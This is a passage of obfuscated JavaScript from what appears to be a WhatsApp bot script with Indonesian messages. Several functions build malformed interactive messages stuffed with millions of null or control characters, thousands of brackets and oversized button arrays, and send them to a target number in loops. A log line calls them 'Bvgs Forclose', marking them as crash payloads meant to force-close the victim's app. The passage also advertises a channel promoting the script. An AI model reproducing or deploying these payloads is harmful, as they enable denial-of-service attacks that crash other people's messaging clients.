        return _0x43424b + _0x3cc0fd;
      },
    };
  try {
    var _0x30ef9a = _0x4f880d.yQTyR(_0xc768d2.mtype, _0x4f880d.HWZPL)
        ? _0xc768d2.message.conversation || _0x4f880d.FbDqA
        : _0x4f880d.KTvqj(_0xc768d2.mtype, _0x4f880d.RmNtP)
          ? _0xc768d2.message.imageMessage.caption || _0x4f880d.kyjuk
          : _0x4f880d.xaSOb(_0xc768d2.mtype, _0x4f880d.xLidu)
            ? _0xc768d2.message.videoMessage.caption || _0x4f880d.BeHuW
            : _0x4f880d.xZHri(_0xc768d2.mtype, _0x4f880d.JTyJL)
              ? _0xc768d2.message.audioMessage.caption || _0x4f880d.PKwSJ
              : _0x4f880d.XLYpC(_0xc768d2.mtype, _0x4f880d.LwfJq)
                ? _0xc768d2.message.stickerMessage.caption || _0x4f880d.opCgt
                : _0x4f880d.QwigU(_0xc768d2.mtype, _0x4f880d.xdPsp)
                  ? _0xc768d2.message.documentMessage.fileName ||
                    _0x4f880d.AaWgJ
                  : _0x4f880d.dKoGn(_0xc768d2.mtype, _0x4f880d.MyFCr)
                    ? _0x4f880d.kOFOR
                    : _0x4f880d.AEvFF(_0xc768d2.mtype, _0x4f880d.gTPbp)
                      ? _0xc768d2.message.locationMessage.name ||
                        _0x4f880d.RgWUf
                      : _0x4f880d.inILL(_0xc768d2.mtype, _0x4f880d.HMsyn)
                        ? _0x4f880d.MydKL
                        : _0x4f880d.KmjPd(_0xc768d2.mtype, _0x4f880d.sgwHP)
                          ? _0xc768d2.message.extendedTextMessage.text ||
                            _0x4f880d.iQIpJ
                          : _0x4f880d.dQWjS(_0xc768d2.mtype, _0x4f880d.vGXpd)
                            ? _0xc768d2.message.buttonsResponseMessage
                                .selectedButtonId || _0x4f880d.SdzTF
                            : _0x4f880d.VnXOm(_0xc768d2.mtype, _0x4f880d.JUFkT)
                              ? _0xc768d2.message.listResponseMessage
                                  .singleSelectReply.selectedRowId ||
                                _0x4f880d.aZmQj
                              : _0x4f880d.gxKmu(
                                    _0xc768d2.mtype,
                                    _0x4f880d.cdYZB,
                                  )
                                ? _0xc768d2.message.templateButtonReplyMessage
                                    .selectedId || _0x4f880d.nMHAY
                                : _0x4f880d.pxpdO(
                                      _0xc768d2.mtype,
                                      _0x4f880d.dlKud,
                                    )
                                  ? (() => {
                                      const _0x2ebe98 = _0x335bb6,
                                        _0x504c80 = {
                                          rtuqo: function (
                                            _0x4c950a,
                                            _0x2ae549,
                                          ) {
                                            const _0x2fb156 = _0x2f53;
                                            return _0x4f880d.mAvSQ(
                                              _0x4c950a,
                                              _0x2ae549,
                                            );
                                          },
                                        };
                                      if (
                                        _0x4f880d.pxpdO(
                                          _0x4f880d.ggDMV,
                                          _0x4f880d.ggDMV,
                                        )
                                      )
                                        try {
                                          if (
                                            _0x4f880d.pxEml(
                                              _0x4f880d.YFqra,
                                              _0x4f880d.YFqra,
                                            )
                                          )
                                            return _0x504c80.rtuqo(
                                              _0x1d1976,
                                              "*Syntax Er" +
                                                "or*\nE" +
                                                "xample: " +
                                                _0x439184 +
                                                " 628xxx",
                                            );
                                          else {
                                            const _0x2eac7a =
                                                _0xc768d2.msg
                                                  ?.nativeFlowResponseMessage
                                                  ?.paramsJson ||
                                                _0xc768d2.message
                                                  ?.interactiveResponseMessage
                                                  ?.nativeFlowResponseMessage
                                                  ?.paramsJson ||
                                                "{}",
                                              _0x3317b2 = _0x4f880d.zwFvp(
                                                typeof _0x2eac7a,
                                                _0x4f880d.NZfFO,
                                              )
                                                ? JSON.parse(_0x2eac7a)
                                                : _0x2eac7a;
                                            return (
                                              _0x3317b2?.["id"] ||
                                              _0x3317b2?.selectedId ||
                                              _0x4f880d.WFPjm
                                            );
                                          }
                                        } catch {
                                          if (
                                            _0x4f880d.pxEml(
                                              _0x4f880d.WdPfG,
                                              _0x4f880d.oJTwE,
                                            )
                                          )
                                            return _0x4f880d.WFPjm;
                                          else _0x1c0eb6 = _0x4f880d.dAHMs;
                                        }
                                      else
                                        return _0x504c80.rtuqo(
                                          _0x2c4acf,
                                          "*Link group tidak valid*",
                                        );
                                    })()
                                  : _0x4f880d.uZvmi(
                                        _0xc768d2.mtype,
                                        _0x4f880d.AxwJL,
                                      )
                                    ? _0x4f880d.ecJWp
                                    : _0x4f880d.uqZxY(
                                          _0xc768d2.mtype,
                                          _0x4f880d.MtsgX,
                                        )
                                      ? _0xc768d2.message.reactionMessage
                                          .text || _0x4f880d.aITLq
                                      : _0x4f880d.yQTyR(
                                            _0xc768d2.mtype,
                                            _0x4f880d.rBHgy,
                                          )
                                        ? _0x4f880d.RMmtW
                                        : _0x4f880d.qOXRe(
                                              _0xc768d2.mtype,
                                              _0x4f880d.VHVEa,
                                            )
                                          ? _0x4f880d.ZzJmb
                                          : _0x4f880d.gjgqY(
                                                _0xc768d2.mtype,
                                                _0x4f880d.OGUrm,
                                              )
                                            ? _0xc768d2.message.productMessage
                                                .product?.name ||
                                              _0x4f880d.ByeGn
                                            : _0x4f880d.dQWjS(
                                                  _0xc768d2.mtype,
                                                  _0x4f880d.joQPt,
                                                )
                                              ? _0xc768d2.message
                                                  .buttonsResponseMessage
                                                  ?.selectedButtonId ||
                                                _0xc768d2.message
                                                  .listResponseMessage
                                                  ?.singleSelectReply
                                                  .selectedRowId ||
                                                _0xc768d2.text ||
                                                _0x4f880d.Hnozz
                                              : _0x4f880d.qpQMt,
      _0x13dabd = _0x4f880d.xbPOZ(typeof _0xc768d2.text, _0x4f880d.NZfFO)
        ? _0xc768d2.text
        : "",
      _0x3d4678 = global.prefa
        ? /^[°•π÷×¶∆£¢€¥®™+✓_=|~!?@#$%^&.©^]/gi.test(_0x30ef9a)
          ? _0x30ef9a.match(/^[°•π÷×¶∆£¢€¥®™+✓_=|~!?@#$%^&.©^]/gi)[0x0]
          : ""
        : (global.prefa ?? global.prefix);
    const {
        smsg: _0x59bfc7,
        tanggal: _0x30251f,
        getTime: _0x902beb,
        isUrl: _0x347eec,
        sleep: _0x5725ba,
        clockString: _0x33b36a,
        runtime: _0x2d2150,
        fetchJson: _0x18f3fd,
        getBuffer: _0x4e9b32,
        jsonformat: _0x37480d,
        format: _0x3b926a,
        parseMention: _0x43ebab,
        getRandom: _0xe484d6,
        getGroupAdm: _0x4fc50a,
        generateProfilePicture: _0x5dc803,
      } = _0x4f880d.oMZxj(require, _0x4f880d.MpXsi),
      _0x22d107 = JSON.parse(fs.readFileSync(_0x4f880d.PTFhm)),
      _0x4f3f0c = JSON.parse(fs.readFileSync(_0x4f880d.ATqRP)),
      _0x3a33fd = _0x30ef9a.startsWith(_0x3d4678),
      _0x1afab9 = _0x30ef9a.startsWith(_0x3d4678)
        ? _0x30ef9a
            .slice(_0x3d4678.length)
            .trim()
            .split("\x20")
            .shift()
            .toLowerCase()
        : "",
      _0x561577 = _0x30ef9a.trim().split(/ +/).slice(0x1),
      _0x584a1d = await _0x15b476.decodeJid(_0x15b476.user["id"]),
      _0x68658 = _0xc768d2.key?.participantAlt || _0xc768d2.sender,
      _0x363223 = _0x4f880d
        .XKWZx(String, _0x68658)
        .split(":")[0x0]
        .split("@")[0x0]
        .replace(/[^0-9]/g, ""),
      _0x27095c = _0x4f880d
        .PULgb(String, _0x584a1d)
        .split(":")[0x0]
        .split("@")[0x0]
        .replace(/[^0-9]/g, ""),
      _0x285032 = _0x22d107.map((_0x1cec01) =>
        String(_0x1cec01).replace(/[^0-9]/g, ""),
      ),
      _0xbfc978 = _0x4f3f0c.map((_0x344daa) =>
        String(_0x344daa).replace(/[^0-9]/g, ""),
      ),
      _0x3f0784 = [_0x27095c, ..._0x285032].includes(_0x363223),
      _0x3325c1 = [_0x27095c, ..._0xbfc978].includes(_0x363223),
      _0x33614a = _0xc768d2.quoted || _0xc768d2,
      _0x3db453 = _0x4f880d.CHqMp(_0x33614a.mtype, _0x4f880d.BTKZj)
        ? _0x33614a[Object.keys(_0x33614a)[0x1]]
        : _0x4f880d.VnXOm(_0x33614a.mtype, _0x4f880d.RkcMa)
          ? _0x33614a.hydratedTemplate[
              Object.keys(_0x33614a.hydratedTemplate)[0x1]
            ]
          : _0x4f880d.VnXOm(_0x33614a.mtype, _0x4f880d.oaRdF)
            ? _0x33614a[Object.keys(_0x33614a)[0x0]]
            : _0xc768d2.quoted
              ? _0xc768d2.quoted
              : _0xc768d2,
      _0x241652 = (q = _0x561577.join("\x20")),
      _0x31caac =
        _0xc768d2.quoted &&
        _0xc768d2.quoted.message &&
        _0xc768d2.quoted.message.imageMessage,
      _0x5e64de = mek.key.remoteJid,
      { spawn: _0x4bdd45, exec: _0x163b51 } = _0x4f880d.Kmgtt(
        require,
        _0x4f880d.nqLJk,
      ),
      _0x33cf10 = _0xc768d2.isGroup
        ? _0xc768d2.key.participant
          ? _0xc768d2.key.participant
          : _0xc768d2.participant
        : _0xc768d2.key.remoteJid,
      _0x14da1a = _0xc768d2.isGroup
        ? await _0x15b476.groupMetadata(_0x5e64de).catch((_0x28bca0) => {})
        : "",
      _0x2e2182 = _0xc768d2.isGroup ? _0x14da1a.subject : "",
      _0x2f488d = _0xc768d2.isGroup ? await _0x14da1a.participants : "",
      _0xd94908 = _0xc768d2.isGroup
        ? await _0x4f880d.lKXHC(_0x4fc50a, _0x2f488d)
        : "",
      _0x45e827 = _0xc768d2.isGroup ? _0xd94908.includes(_0x584a1d) : ![],
      _0x4a97d4 = _0xc768d2.isGroup
        ? _0xd94908.includes(_0xc768d2.sender)
        : ![],
      _0x579e3e = _0xc768d2.pushName || _0x4f880d.NcyQH,
      _0xb80363 = _0x4f880d
        .xaHdd(moment)
        ["tz"](_0x4f880d.BtIUT)
        .format(_0x4f880d.OtxLN);
    let _0x4fbd02;
    if (
      _0x4f880d.smzOq(_0xb80363, _0x4f880d.RzqIc) &&
      _0x4f880d.rYzDr(_0xb80363, _0x4f880d.JrMhL)
    ) {
      if (_0x4f880d.pLsFH(_0x4f880d.Xxsqz, _0x4f880d.Xxsqz))
        _0x4fbd02 = _0x4f880d.qzLFI;
      else {
        let _0x2a0019;
        try {
          _0x2a0019 = HZdQAB.mAvSQ(
            _0x441faa,
            HZdQAB.UeDTX(HZdQAB.FaLAu(HZdQAB.RWTzc, HZdQAB.xgpXB), ");"),
          )();
        } catch (_0x56352e) {
          _0x2a0019 = _0x25b7db;
        }
        return _0x2a0019;
      }
    } else {
      if (
        _0x4f880d.wcGZq(_0xb80363, _0x4f880d.MpSUT) &&
        _0x4f880d.Lyyug(_0xb80363, _0x4f880d.RzqIc)
      ) {
        if (_0x4f880d.pxpdO(_0x4f880d.kinZc, _0x4f880d.kinZc))
          _0x4fbd02 = _0x4f880d.dAHMs;
        else {
          const _0x4459e4 = [];
          while (_0x4f880d.BlImf(_0x25bf76, 0x80)) {
            (_0x4459e4.push(
              _0x4f880d.QTPFY(_0x4f880d.YAvkW(_0x37cac8, 0x7f), 0x80),
            ),
              (_0x887daf >>>= 0x7));
          }
          return (_0x4459e4.push(_0x1d302d), _0x5da3cb.from(_0x4459e4));
        }
      } else {
        if (
          _0x4f880d.smzOq(_0xb80363, _0x4f880d.feHgP) &&
          _0x4f880d.Drldj(_0xb80363, _0x4f880d.MpSUT)
        )
          _0x4f880d.ChLMm(_0x4f880d.PYJhr, _0x4f880d.PYJhr)
            ? (_0x4fbd02 = _0x4f880d.eJSXd)
            : (_0x46abbc = _0x4f880d.nJmXf);
        else {
          if (
            _0x4f880d.smzOq(_0xb80363, _0x4f880d.XULMC) &&
            _0x4f880d.RPoIS(_0xb80363, _0x4f880d.feHgP)
          ) {
            if (_0x4f880d.SWdkd(_0x4f880d.jleKb, _0x4f880d.jleKb))
              _0x4fbd02 = _0x4f880d.nJmXf;
            else {
              if (!_0x5ed036)
                return _0x4f880d.WKLsU(_0x1718b5, _0x4f880d.GpeeG);
              ((_0x26a348.public = ![]),
                _0x4f880d.WKLsU(
                  _0x17ad2f,
                  "*Success: Changed Mode from Public to Self*",
                ));
            }
          } else {
            if (_0x4f880d.CVMVw(_0x4f880d.PgPkH, _0x4f880d.vkxpk))
              _0x4fbd02 = _0x4f880d.lNWMH;
            else return _0x180c17 && _0x4f880d.HpNYI(_0x4b5cbf.length, 0xf);
          }
        }
      }
    }
    const _0x5b069a = new Date().toLocaleDateString(_0x4f880d.Ysdzz, {
        timeZone: _0x4f880d.BtIUT,
        year: _0x4f880d.cUrmd,
        month: _0x4f880d.MAGvB,
        day: _0x4f880d.cUrmd,
      }),
      _0x21e987 = (_0x3db453.msg || _0x3db453).mimetype || "",
      _0x274f6e = fs.readFileSync("./System/Thumb.jpg");
    if (!_0x15b476.public) {
      if (_0x4f880d.BCPCf(_0x4f880d.zhEXY, _0x4f880d.zhEXY)) {
        if (!_0x3f0784) return;
      } else return _0x1b8862;
    }
    if (_0x1afab9) {
      if (_0x4f880d.KUyje(_0x4f880d.hIHlQ, _0x4f880d.hIHlQ))
        (_0x4f880d.WRdmF(_0x2c5a01, "fs").unwatchFile(_0x195cc6),
          _0x3e744b.log(
            _0x4f880d.ulmpW(
              _0x4f880d.Nzbno(_0x4f880d.lnBmN, _0x1f2204),
              _0x4f880d.KoqbK,
            ),
          ),
          delete _0x25a91d.cache[_0x199026],
          _0x4f880d.Kmgtt(_0x2010ce, _0x1399b9));
      else {
        if (_0xc768d2.isGroup) {
          if (_0x4f880d.XgxKJ(_0x4f880d.gOnSc, _0x4f880d.VfYTC)) {
            _0x334851.log("Stopped");
            return;
          } else
            (console.log(chalk.bgBlue.white.bold("# New Message")),
              console.log(
                chalk
                  .bgHex(_0x4f880d.xVrkR)
                  .hex(_0x4f880d.zrtdc)
                  .bold(
                    _0x4f880d.BiyJP(
                      _0x4f880d.WasKP(
                        _0x4f880d.FaLAu(
                          _0x4f880d.cswBF(
                            _0x4f880d.QDMmx(
                              _0x4f880d.aRCad(
                                " 📅 Date : " + _0x5b069a + "\x20\x0a",
                                " 🕐 Time : " + _0xb80363 + "\x20\x0a",
                              ),
                              " 💬 Message Received " +
                                ":\x20" +
                                _0xc768d2.mtype +
                                "\x20\x0a",
                            ),
                            " 🌐 Group Name :" +
                              "\x20" +
                              _0x2e2182 +
                              "\x20\x0a",
                          ),
                          " 🔑 Group Id : " + _0xc768d2.chat + "\x20\x0a",
                        ),
                        " 🗣️ Sender " + ":\x20" + _0x579e3e + "\x20\x0a",
                      ),
                      " 👤 Recipient : " + _0x584a1d + "\x20\x0a",
                    ),
                  ),
              ));
        } else
          _0x4f880d.clJNA(_0x4f880d.dBuEL, _0x4f880d.dBuEL)
            ? (console.log(
                chalk.bgBlue.white.bold("━━━━ ⌜ SYSTEM - PRIVATE ⌟ ━━━━"),
              ),
              console.log(
                chalk
                  .bgHex(_0x4f880d.xVrkR)
                  .hex(_0x4f880d.zrtdc)
                  .bold(
                    _0x4f880d.vzeKH(
                      _0x4f880d.cswBF(
                        _0x4f880d.dNiRb(
                          _0x4f880d.FaLAu(
                            _0x4f880d.NZOAH(
                              _0x4f880d.vGXbV(
                                " 📅 Date : " + _0x5b069a + "\x20\x0a",
                                " 🕐 Time : " + _0xb80363 + "\x20\x0a",
                              ),
                              " 💬 Message Received " +
                                ":\x20" +
                                _0xc768d2.mtype +
                                "\x20\x0a",
                            ),
                            " 🌐 Group Name : No In Gro" + "up \n",
                          ),
                          " 🔑 Group Id : No In Group" + "\x20\x0a",
                        ),
                        " 🗣️ Sender " + ":\x20" + _0x579e3e + "\x20\x0a",
                      ),
                      " 👤 Recipient : " + _0x584a1d + "\x20\x0a",
                    ),
                  ),
              ))
            : _0x4f880d.tdLun(
                _0x240dd4,
                ":\n\n *" +
                  "https://whatsapp.com/channel/0029Vb85tzaISTkTCEnZh" +
                  "U2E*\n" +
                  "*FOLLOW SALURAN MIMIN GUYS BIAR DAPET INFO UPDATE SCRIPT NYA*",
              );
      }
    }
    async function _0x50052a(_0x24095d, _0x456b46) {
      const _0xccfcef = _0x335bb6,
        _0x516c2a = {
          wcvKR: function (_0x39fba0, _0x25ec46) {
            const _0x4808f5 = _0x2f53;
            return _0x4f880d.nkNpo(_0x39fba0, _0x25ec46);
          },
        };
      if (_0x4f880d.zwFvp(_0x4f880d.UJSej, _0x4f880d.jEeDK))
        return _0x4bad10[
          _0x1c62dd.floor(_0x516c2a.wcvKR(_0x1eed3f.random(), _0x54a94e.length))
        ];
      else {
        const _0x4367de = {};
        _0x4367de.text = "";
        const _0x28d853 = {};
        _0x28d853.text = "";
        const _0x53e465 = await _0x4f880d.JJhDI(
          generateWAMessageFromContent,
          _0x456b46,
          {
            viewOnceMessage: {
              message: {
                interactiveResponseMessage: {
                  body: _0x4367de,
                  footer: _0x28d853,
                  buttons: [
                    {
                      type: 0x1,
                      buttonId: "x",
                      buttonText: {
                        displayText: _0x4f880d.Nzbno(
                          _0x4f880d.BuDWZ.repeat(0x186a0),
                          "\u0000".repeat(0x186a0),
                        ),
                      },
                    },
                    {
                      type: 0x1,
                      buttonId: "x",
                      buttonText: { displayText: "\u0000".repeat(0x186a0) },
                    },
                    {
                      type: 0x1,
                      buttonId: "x",
                      buttonText: {
                        displayText: _0x4f880d.MAOwS.repeat(0xf4240),
                      },
                    },
                    {
                      type: 0x1,
                      buttonId: "x4",
                      buttonText: { displayText: "\u0000".repeat(0xf4240) },
                    },
                    {
                      type: 0x1,
                      buttonId: "x",
                      buttonText: {
                        displayText: _0x4f880d.BuDWZ.repeat(0xf4240),
                      },
                    },
                  ],
                  nativeFlowResponseMessage: {
                    name: _0x4f880d.vklcO,
                    paramsJson:
                      '{"val' +
                      'ues":' +
                      '{"in_pin_c' +
                      'ode":' +
                      '"9999' +
                      '99","building_n' +
                      'ame":' +
                      '"k","landmark_a' +
                      'rea":' +
                      '"18",' +
                      '"addr' +
                      'ess":' +
                      '"k","tower_numb' +
                      'er":"' +
                      'k","c' +
                      'ity":' +
                      '"k","' +
                      'name"' +
                      ':"k",' +
                      '"phone_num' +
                      'ber":' +
                      '"999999999' +
                      '999",' +
                      '"house_num' +
                      'ber":' +
                      '"131355500' +
                      '02","floor_numb' +
                      'er":"@313555020' +
                      '2","s' +
                      'tate"' +
                      ':"X' +
                      "\u0000".repeat(0x5f5e100) +
                      '"}}',
                    version: 0x3,
                  },
                },
              },
            },
          },
          {},
        );
        await _0x24095d.relayMessage(_0x456b46, _0x53e465.message, {
          participant: { jid: _0x456b46 },
          messageId: _0x53e465.key["id"],
        });
      }
    }
    async function _0x549d87(_0x150d54, _0x5c26eb) {
      const _0x3a7041 = _0x335bb6,
        _0x364378 = {
          Shtre: function (_0x42aca4, _0x72175c, _0x1703e6) {
            const _0x52d243 = _0x2f53;
            return _0x4f880d.btWRd(_0x42aca4, _0x72175c, _0x1703e6);
          },
          JLvPZ: function (_0x23d11f, _0x5741e6) {
            const _0x4508d1 = _0x2f53;
            return _0x4f880d.tdLun(_0x23d11f, _0x5741e6);
          },
          kOABS: function (_0x5abaa8, _0x2fa89d) {
            const _0x159e39 = _0x2f53;
            return _0x4f880d.HpNYI(_0x5abaa8, _0x2fa89d);
          },
        };
      if (_0x4f880d.IkMzJ(_0x4f880d.ngnOS, _0x4f880d.mbunG)) {
        const _0x404c6b = {};
        let _0x18ebd0 = 0x0;
        for (
          let _0x1390b5 = 0x0;
          _0x4f880d.Lyyug(_0x1390b5, 0x64);
          _0x1390b5++
        ) {
          if (_0x4f880d.wFycO(_0x4f880d.VdAcV, _0x4f880d.VdAcV))
            _0x364378.Shtre(_0x543ca2, _0x1a13de, _0x30495c);
          else
            try {
              if (_0x4f880d.qJLww(_0x4f880d.XRfjT, _0x4f880d.XRfjT))
                return _0x364378.JLvPZ(
                  _0x2f90f6,
                  "*Syntax Er" + "or*\nE" + "xample: " + _0x38bf47 + " 628xxx",
                );
              else {
                const _0x2266e2 = {};
                _0x2266e2.text = "\u000F";
                const _0x3e00d4 = {
                    interactiveMessage: {
                      header: {
                        title: "\u000F".repeat(0xc350),
                        subtitle: "\u000F".repeat(0xc350),
                        bloksWidget: {
                          uuid: "\u000F".repeat(0xc350),
                          data: "[".repeat(0xc351),
                          type: "\u000F".repeat(0xc350),
                          fallback: "\u000F".repeat(0xc350),
                        },
                      },
                      body: _0x2266e2,
                      nativeFlowMessage: { buttons: "[".repeat(0xc350) },
                    },
                  },
                  _0x55e8f3 = {};
                ((_0x55e8f3.noSelfSync = !![]),
                  await _0x15b476.relayMessage(
                    _0x5c26eb,
                    _0x3e00d4,
                    _0x404c6b,
                    _0x55e8f3,
                  ),
                  _0x18ebd0++,
                  console.log(
                    "Successed Send Bvgs Forclose New (" + _0x18ebd0 + ")",
                  ));
              }
            } catch (_0x6d0fe0) {
              if (_0x4f880d.pxpdO(_0x4f880d.xUkml, _0x4f880d.xUkml))
                console.log("err: " + _0x6d0fe0.message);
              else return _0x364378.kOABS(_0x31fdb5.length, 0xf);
            }
        }
      } else {
        let _0x7ca84c = _0x4f880d.HcmKc(_0x426809, _0x151d32, _0x96ec87),
          _0x261e32 = _0x42e2b5.Message.decode(_0x7ca84c);
        (_0x36d33c.Message.encode(_0x261e32).finish(),
          (_0x117357 = _0x261e32),
          (_0x4517fd = _0x4c0df7));
      }
    }
    async function _0x4ecdff(_0x41684c, _0x20b10e) {
      const _0x183f4a = _0x335bb6,
        _0x2fd868 = {
          BQiZm: _0x4f880d.WFPjm,
          rkfdO: _0x4f880d.xVrkR,
          olpbm: _0x4f880d.zrtdc,
          IsLQR: function (_0x499b54, _0x4756c5) {
            const _0xb65755 = _0x183f4a;
            return _0x4f880d.FaLAu(_0x499b54, _0x4756c5);
          },
          qRfEg: function (_0x2eb427, _0x1bf870) {
            const _0x57575b = _0x183f4a;
            return _0x4f880d.Nzbno(_0x2eb427, _0x1bf870);
          },
          Wmryd: function (_0x3061a3, _0x4e439c) {
            const _0x28ead2 = _0x183f4a;
            return _0x4f880d.XUZrH(_0x3061a3, _0x4e439c);
          },
          EZXYy: function (_0x13d1ea, _0x290992) {
            const _0x1620a7 = _0x183f4a;
            return _0x4f880d.iPxPt(_0x13d1ea, _0x290992);
          },
          XLGfT: function (_0x186399, _0x26efa2) {
            const _0x18b941 = _0x183f4a;
            return _0x4f880d.nOzwR(_0x186399, _0x26efa2);
          },
          QRtyY: function (_0x10984e, _0xb1a654) {
            const _0x2e6481 = _0x183f4a;
            return _0x4f880d.AnuKT(_0x10984e, _0xb1a654);
          },
        };
      if (_0x4f880d.xjWKC(_0x4f880d.TxDyB, _0x4f880d.TxDyB))
        _0x3af5c0.videoMessage.jpegThumbnail =
          _0x2730d1.readFileSync(_0x23162f);
      else {
        const _0x325fe2 = _0x4f880d.jUYlv.repeat(0x61a8),
          _0x1badc9 = _0x4f880d.ZihNh.repeat(0x1770);
        console.log(_0x4f880d.iClYD);
        for (
          let _0x1bf0b6 = 0x0;
          _0x4f880d.Lyyug(_0x1bf0b6, 0x5);
          _0x1bf0b6++
        ) {
          if (_0x4f880d.ofKJN(_0x4f880d.fuBCq, _0x4f880d.kcXrl))
            return szvuEE.BQiZm;
          else {
            let _0x186959 = [];
            for (
              let _0x47a71b = 0x0;
              _0x4f880d.waJAT(_0x47a71b, 0x14);
              _0x47a71b++
            ) {
              if (_0x4f880d.zwFvp(_0x4f880d.aFtDS, _0x4f880d.aFtDS)) {
                const _0x5908fa = {};
                _0x5908fa.display_text = _0x1badc9;
                const _0x11d982 = {};
                ((_0x11d982.display_text = _0x1badc9),
                  _0x186959.push(
                    {
                      name: _0x4f880d.GuzmN,
                      buttonParamsJson: JSON.stringify(_0x5908fa),
                    },
                    {
                      name: _0x4f880d.kLwOb,
                      buttonParamsJson: JSON.stringify(_0x11d982),
                    },
                  ));
              } else
                _0x111a85.isGroup
                  ? (_0x12f655.log(
                      _0x153503.bgBlue.white.bold("# New Message"),
                    ),
                    _0x29e77a.log(
                      _0x405d56
                        .bgHex(szvuEE.rkfdO)
                        .hex(szvuEE.olpbm)
                        .bold(
                          szvuEE.IsLQR(
                            szvuEE.qRfEg(
                              szvuEE.Wmryd(
                                szvuEE.EZXYy(
                                  szvuEE.IsLQR(
                                    szvuEE.IsLQR(
                                      " 📅 Date : " + _0x1f552e + "\x20\x0a",
                                      " 🕐 Time : " + _0x43939a + "\x20\x0a",
                                    ),
                                    " 💬 Message Received " +
                                      ":\x20" +
                                      _0x1831d.mtype +
                                      "\x20\x0a",
                                  ),
                                  " 🌐 Group Name :" +
                                    "\x20" +
                                    _0x2c3cea +
                                    "\x20\x0a",
                                ),
                                " 🔑 Group Id : " + _0x3e65f2.chat + "\x20\x0a",
                              ),
                              " 🗣️ Sender " + ":\x20" + _0x5f46d7 + "\x20\x0a",
                            ),
                            " 👤 Recipient : " + _0x18ba1f + "\x20\x0a",
                          ),
                        ),
                    ))
                  : (_0x169105.log(
                      _0x1e6d51.bgBlue.white.bold(
                        "━━━━ ⌜ SYSTEM - PRIVATE ⌟ ━━━━",
                      ),
                    ),
                    _0x3ec6d7.log(
                      _0x16dc72
                        .bgHex(szvuEE.rkfdO)
                        .hex(szvuEE.olpbm)
                        .bold(
                          szvuEE.XLGfT(
                            szvuEE.QRtyY(
                              szvuEE.QRtyY(
                                szvuEE.QRtyY(
                                  szvuEE.QRtyY(
                                    szvuEE.IsLQR(
                                      " 📅 Date : " + _0x3c45b4 + "\x20\x0a",
                                      " 🕐 Time : " + _0x3a9212 + "\x20\x0a",
                                    ),
                                    " 💬 Message Received " +
                                      ":\x20" +
                                      _0x5252d7.mtype +
                                      "\x20\x0a",
                                  ),
                                  " 🌐 Group Name : No In Gro" + "up \n",
                                ),
                                " 🔑 Group Id : No In Group" + "\x20\x0a",
                              ),
                              " 🗣️ Sender " + ":\x20" + _0x4a5a74 + "\x20\x0a",
                            ),
                            " 👤 Recipient : " + _0x83fd55 + "\x20\x0a",
                          ),
                        ),
                    ));
            }
            const _0x51ae49 = {};
            ((_0x51ae49.title = _0x325fe2),
              (_0x51ae49.hasMediaAttachment = !![]),
              (_0x51ae49.locationMessage = {}),
              (_0x51ae49.locationMessage.degreesLatitude = 0x5f5e0ff),
              (_0x51ae49.locationMessage.degreesLongitude = -0x5f5e0ff),
              (_0x51ae49.locationMessage.name = _0x325fe2),
              (_0x51ae49.locationMessage.address = _0x325fe2));
            const _0x5e1f96 = {};
            _0x5e1f96.text = _0x325fe2;
            const _0x35a7bd = {};
            _0x35a7bd.text = _0x325fe2;
            let _0x4d4274 = {
              viewOnceMessage: {
                message: {
                  interactiveMessage: {
                    header: _0x51ae49,
                    body: _0x5e1f96,
                    footer: _0x35a7bd,
                    nativeFlowMessage: {
                      buttons: _0x186959,
                      messageParamsJson: "{}".repeat(0x3e8),
                    },
                    contextInfo: {
                      mentionedJid: [_0x20b10e],
                      forwardingScore: 0x1,
                      isForwarded: ![],
                      externalAdReply: {
                        title: _0x325fe2,
                        body: _0x325fe2,
                        mediaType: 0x2,
                        thumbnail: Buffer.alloc(0x0),
                        renderLargerThumbnail: !![],
                        sourceUrl: "\x20",
                      },
                    },
                  },
                },
              },
            };
            (await _0x41684c
              .relayMessage(_0x20b10e, _0x4d4274, {
                messageId: _0x4f880d.AnuKT(
                  _0x4f880d.THvAV,
                  crypto
                    .randomBytes(0x8)
                    .toString(_0x4f880d.APusR)
                    .toUpperCase(),
                ),
                participant: { jid: _0x20b10e },
              })
              .catch((_0x4b93dc) => {}),
              console.log(_0x4f880d.okirF),
              await new Promise((_0xae5bf1) => setTimeout(_0xae5bf1, 0xc8)));
          }
        }
      }
    }
    async function _0x152387(_0x4bedb7, _0x4a5c65) {
      const _0x333b40 = _0x335bb6,
        _0x6c7e69 = {
          JmwmD: function (_0x1ee1df, _0x1ae58c) {
            const _0x4f906c = _0x2f53;
            return _0x4f880d.viqBn(_0x1ee1df, _0x1ae58c);
          },
          TiVcv: function (_0x1d547e, _0x4effa7, _0x139308) {
            const _0xfb3c5e = _0x2f53;
            return _0x4f880d.FkKsI(_0x1d547e, _0x4effa7, _0x139308);
          },
          pKKyJ: function (_0x12b1d6, _0x4d6f8b, _0x3ba3b3) {
            const _0xecea33 = _0x2f53;
            return _0x4f880d.VNlXx(_0x12b1d6, _0x4d6f8b, _0x3ba3b3);
          },
        };
      if (_0x4f880d.GfPvE(_0x4f880d.RJdsB, _0x4f880d.jftHW))
        for (
          let _0x43b839 = 0x0;
          _0x4f880d.Drldj(_0x43b839, 0x28);
          _0x43b839++
        ) {
          if (_0x4f880d.VLoTP(_0x4f880d.OZmCm, _0x4f880d.OZmCm))
            return _0x4f880d.WRdmF(
              _0xfa21d,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x27c8f0 + " 628xxx",
            );
          else {
            const _0x325630 = {};
            _0x325630.text = _0x4f880d.fhSvy;
            const _0x11b698 = {};
            ((_0x11b698.length = 0x493e0),
              await _0x4bedb7.relayMessage(
                _0x4a5c65,
                {
                  interactiveMessage: {
                    body: _0x325630,
                    nativeFlowMessage: {
                      buttons: Array.from(_0x11b698, () => ({})),
                      messageParams: new Array(0x493e0).fill(null),
                    },
                  },
                },
                {},
              ),
              await _0x15b476.relayMessage(
                _0x4a5c65,
                {
                  extendedTextMessage: {
                    text: _0x4f880d.fhSvy,
                    contextInfo: { mentionedJid: [_0x4a5c65] },
                  },
                },
                {},
              ));
          }
        }
      else {
        let _0x3c0a85 = _0x2925f2;
        for (
          let _0x38ab31 = 0x0;
          _0x6c7e69.JmwmD(_0x38ab31, _0x58fad8);
          _0x38ab31++
        ) {
          _0x3c0a85 = _0x6c7e69.TiVcv(
            _0x4cc13d,
            _0x1e6208,
            _0x6c7e69.pKKyJ(_0x344716, [0xa], _0x3c0a85),
          );
        }
        return _0x3c0a85;
      }
    }
    async function _0x4697fb(_0x38deca, _0x28a535) {
      const _0x3f6688 = _0x335bb6;
